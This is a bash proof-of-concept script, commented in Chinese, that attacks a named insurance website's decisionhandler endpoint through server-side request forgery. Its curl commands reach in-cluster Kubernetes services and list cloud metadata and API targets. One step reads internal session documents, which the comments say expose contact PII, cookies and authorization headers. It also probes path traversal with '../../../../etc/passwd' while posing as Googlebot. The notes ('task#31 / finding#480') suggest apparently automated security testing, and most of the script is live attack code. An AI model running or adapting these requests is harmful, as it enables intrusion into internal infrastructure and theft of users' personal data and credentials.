#!/usr/bin/env bash
# auto-insurance.money.com /kube/decisionhandler/ base 参数 server-side request validation —— 内容可读型
# 用法: TARGET=auto-insurance.money.com bash decisionhandler_base_server-side_request_validation.sh <base64url 目标前缀 或 "neg">
set -u
TARGET="${TARGET:-auto-insurance.money.com}"
UA="${ARTEX_UA:-Mozilla/5.0}"
UUID="${UUID:-22269000-1111-4111-8111-000000000069}"
SLEEP="${SLEEP:-4}"

b64() { python3 -c "import base64,sys;print(base64.urlsafe_b64encode(sys.argv[1].encode()).decode().rstrip('='))" "$1"; }

req() { # $1 = base(可空)
  local base_q=""
  [ -n "${1:-}" ] && base_q="&base=$1"
  sleep "$SLEEP"
  curl -sS -A "$UA" \
    "https://${TARGET}/kube/decisionhandler/?product=auto&slideTree=default&wizsid=${UUID}&mobile=0${base_q}" \
    -o "/tmp/dh_$2.json" -w "%-6s http=%{http_code} size=%{size_download}\n" "$2"
  python3 - "$2" <<'PY'
import json,sys
p=f"/tmp/dh_{sys.argv[1]}.json"
try: d=json.load(open(p))
except Exception as e:
    print("  [not-json]",open(p,'rb').read()[:200]); raise SystemExit
r=d.get("response",{})
print("  path:",r.get("path"))
print("  treeFetchError:",r.get("treeFetchError"))
t=r.get("tree")
print("  tree:",type(t).__name__ if t is not None else "null", (str(t)[:300] if t is not None else ""))
PY
}

echo "== 0) baseline (no base) =="
req "" base
# 期望: http=200 size≈19555; path=slidetrees/auto/default.json; tree=dict

echo "== 1) negative control base=http://127.0.0.1:1/? =="
req "$(b64 'http://127.0.0.1:1/?')" neg
# 期望: http=200 size≈344; path=http://127.0.0.1:1/?/slidetrees/auto/default.json; tree=null; treeFetchError=True

echo "== 2) content-readable PoC -> in-cluster svc =="
INNER="http://decisionhandler.default.svc.cluster.local:80/?product=auto&slideTree=default&wizsid=${UUID}&mobile=0&x="
req "$(b64 "$INNER")" poc
# 期望: http=200 size≈20182; tree=dict(内部服务返回的完整 JSON) => server-side request validation 成立

# 其它可试内网目标（只读、低频）：
#   http://127.0.0.1:15000/server_info?x=            # Envoy admin（本例 tree:null，无监听）
#   http://127.0.0.1:3000/                          # 其它本地 HTTP
#   http://kubernetes.default.svc/api               # 需返回 JSON 对象才回显
#   http://169.254.169.254/latest/meta-data/        # 元数据多为 text/plain，可能不回显

# ================= 2026-11-12 task#31 / finding#480 复验扩展 =================
# 结论：同一原语，补充三条新事实（均只读 GET，Googlebot UA，--noproxy '*'，每发随机 zzq，串行 3.2s）
#   A. 标准 base64（含 '=' 填充）+ 整串百分号编码 同样可用，不必强求 base64url 去填充；
#      只有 base64url 里出现 '_' 时才触发 400（见 negative 条目 858）。
#   B. 可跨服务读集群内 sessioncachehandler 的会话文档，回显含 contact PII、请求头(cookie/authorization)、
#      CosmosDB 元数据(_rid/_self/_etag/_ts/partitionKey)。
#   C. 成功且上游返回 HTML 时，response.tree 是 HTML 的 char-map（不是 tree:null）；
#      只有连不上/非 200 才 tree:null + treeFetchError:true。
# 另：不传 base 时 slideTree 未过滤 ../，可穿越到默认 base 主机的任意路径。

UA='Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'
T='https://auto-insurance.money.com/kube/decisionhandler/'
W=$(python3 -c "import uuid;print(uuid.uuid4())")

# 标准 base64 + 百分号编码的辅助函数
mk() { python3 -c "import base64,urllib.parse,sys;print(urllib.parse.quote(base64.b64encode(sys.argv[1].encode()).decode(),safe=''))" "$1"; }

# --- 基线 ---
curl -sS --noproxy '*' -A "$UA" "$T?product=auto&slideTree=default&wizsid=$W&zzq=1" \
  -o base.json -w 'baseline http=%{http_code} size=%{size_download}\n'
# 200 / 19559B，response.tree=默认 slide tree

# --- 跨服务读内部会话文档 ---
IN='http://sessioncachehandler.default.svc.cluster.local/?encwizsid=<我方派生 encwizsid>&product=auto&x='
curl -sS --noproxy '*' -A "$UA" "$T?product=auto&slideTree=default&wizsid=$W&base=$(mk "$IN")&zzq=2" \
  -o d2_cache_q.body -w 'session http=%{http_code} size=%{size_download}\n'
# 200 / 3316B
# response.path = 内部 URL + /slidetrees/auto/default.json
# response.tree.completedSession = {contact, headers(含 cookie/authorization), _rid/_self/_etag/_ts/partitionKey}

# --- 外站全文（证明不限内网） ---
curl -sS --noproxy '*' -A "$UA" "$T?product=auto&slideTree=default&wizsid=$W&base=$(mk 'http://money.com/wp-json/?x=')&zzq=3" \
  -o d2_wpjson.body -w 'wpjson http=%{http_code} size=%{size_download}\n'
# 200 / 820831B，response.tree.routes 共 831 条

# --- 阴性对照 ---
curl -sS --noproxy '*' -A "$UA" "$T?product=auto&slideTree=default&wizsid=$W&base=$(mk 'http://127.0.0.1:1/')&zzq=4" \
  -o d_neg.body -w 'neg http=%{http_code} size=%{size_download}\n'
# 200，response.tree=null，response.treeFetchError=true

# --- 无 base 时 slideTree 穿越 ---
curl -sS --noproxy '*' -A "$UA" "$T?product=auto&slideTree=../../../../etc/passwd&wizsid=$W&zzq=5" \
  -o d_traversal.body -w 'traversal http=%{http_code} size=%{size_download}\n'
# 200 / 98459B，tree 为默认 base 主机该相对路径返回的 HTML char-map（证明 ../ 未被过滤）
# 注意：这是站点路径穿越取页，不是读到 /etc/passwd 文件内容，别误报 LFI。

# 原始响应与矩阵：/opt/artex/data/tasks/31/i24279/（d2_cache_q.body、d2_wpjson.body、d_traversal.body、matrix.tsv）
